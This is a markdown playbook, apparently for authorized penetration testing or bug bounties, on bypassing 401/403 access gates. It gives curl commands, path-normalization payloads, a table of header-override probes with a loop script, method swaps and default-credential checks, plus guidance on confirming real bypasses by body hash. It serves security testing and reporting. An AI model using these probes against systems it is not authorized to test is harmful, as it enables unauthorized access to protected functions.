# 401 / 403 forbidden-bypass playbook (authorized targets only)

A `403`/`401` on discovery means **protected functionality exists**. On an in-scope target, a gate that can be walked around is a legitimate broken-access-control finding. This file is the full probe set + the discipline to avoid false positives.

> Intent: confirm a *misconfiguration*, capture the proof (the differing response), and report it. Do **not** roam the protected app beyond minimal proof. This is testing, not exploitation.

## Step 0 — baseline the gate (do this first, always)
```bash
curl -sk https://t/admin -o base.body -D base.hdr -w "%{http_code} %{size_download}\n"
BASE_HASH=$(sha1sum base.body | cut -d' ' -f1)
```
Record: status, **body size**, **body sha1**, key headers (`Server`, `WWW-Authenticate`, `Allow`). Every bypass attempt is judged against this — a real bypass returns a **different body hash**, not just a different status.

## Step 1 — path-normalization tricks
Proxy and origin often disagree on how a path normalizes; the gate is on one, the file on the other. Try (against `/admin`):
```
/admin/        /admin/.        /./admin        //admin        /%2e/admin
/admin..;/     /admin;/        /admin..%2f     /%2f/admin      /admin%20
/admin%09      /admin%00       /admin#         /admin?         /Admin   /ADMIN
/admin.json    /admin.html     /admin;.css     /.;/admin       /admin/..;/
/..%2f..%2fadmin   /admin/~      /admin/*        /;/admin
```
Read each one's status **and body hash** vs baseline.

## Step 2 — header overrides
Reverse proxies sometimes trust client headers to re-route or authorize. Send each against the original `/admin`:
| Header | Why |
|---|---|
| `X-Original-URL: /admin` | front proxy rewrites URL after auth check |
| `X-Rewrite-URL: /admin` | same class (different proxy) |
| `X-Forwarded-For: 127.0.0.1` | IP-allowlist for internal/localhost |
| `X-Forwarded-Host: localhost` / internal host | host-based authz |
| `X-Custom-IP-Authorization: 127.0.0.1` | seen in real misconfigs |
| `X-Originating-IP / X-Remote-IP / X-Client-IP: 127.0.0.1` | IP-trust variants |
| `Referer: https://t/admin` | referer-gated UI |
| `X-Forwarded-Proto: https` | proto-gated redirect loop |
| `Host: t.` (trailing dot) | vhost/normalization edge |

```bash
for h in "X-Original-URL: /admin" "X-Rewrite-URL: /admin" "X-Forwarded-For: 127.0.0.1" \
         "X-Forwarded-Host: localhost" "X-Custom-IP-Authorization: 127.0.0.1" "Referer: https://t/admin"; do
  b=$(curl -sk -H "$h" https://t/ )                      # note: path moved into the header for X-Original-URL
  printf "%s | %s | sha=%s\n" "$h" "$(printf '%s' "$b" | wc -c)" "$(printf '%s' "$b" | sha1sum | cut -c1-10)"
done
```

## Step 3 — method + HTTP-version swaps
- A `GET 403` that becomes `POST 200` / `HEAD 200` → method-based bypass (then see `http-methods.md`).
- HTTP/1.0 downgrade: `curl --http1.0 -sk https://t/admin`.
- `405 Method Not Allowed` → read `Allow`, try those verbs.

## Step 4 — auth-context tricks (401 specifically)
- `401` with `WWW-Authenticate: Basic` → try empty / default creds **only if the program permits**; never brute (that's automated abuse).
- `401` at the edge but the asset path is reachable via a sibling unauth route (e.g. `/api/...` reaching the app behind the gate) — discovery often reveals this.

## Telling a REAL bypass from a false positive (the part everyone skips)
A bypass is **only real if the protected content actually comes back**. Checklist:
1. **Body hash differs** from the baseline `403` (`sha1sum`). Same hash = same deny page = not a bypass, regardless of status.
2. **Length differs meaningfully** and the body contains *protected* markers (admin UI, the data, a different `<title>`), not a generic error or login redirect.
3. **It reproduces** (run it twice — caching/edge flaps cause one-off `200`s).
4. **It's the gate, not the WAF:** if the original `403` was a uniform WAF block (identical across all paths), "bypassing" it just means you found a request shape the WAF allows — confirm the *app* gate, not the CDN.

`scripts/try_403_bypass.sh <url>` runs Steps 1–2 and flags only responses whose **body hash ≠ baseline**, so you read 2 candidates instead of 40 status codes.

## Packaged runners
`nomore403`, `byp4xx`, `4-ZERO-3`, `dontgo403` — convenient, but they emit lots of "200" rows. Apply the body-hash discipline above to their output too; a status-only "bypass" list is mostly false positives.
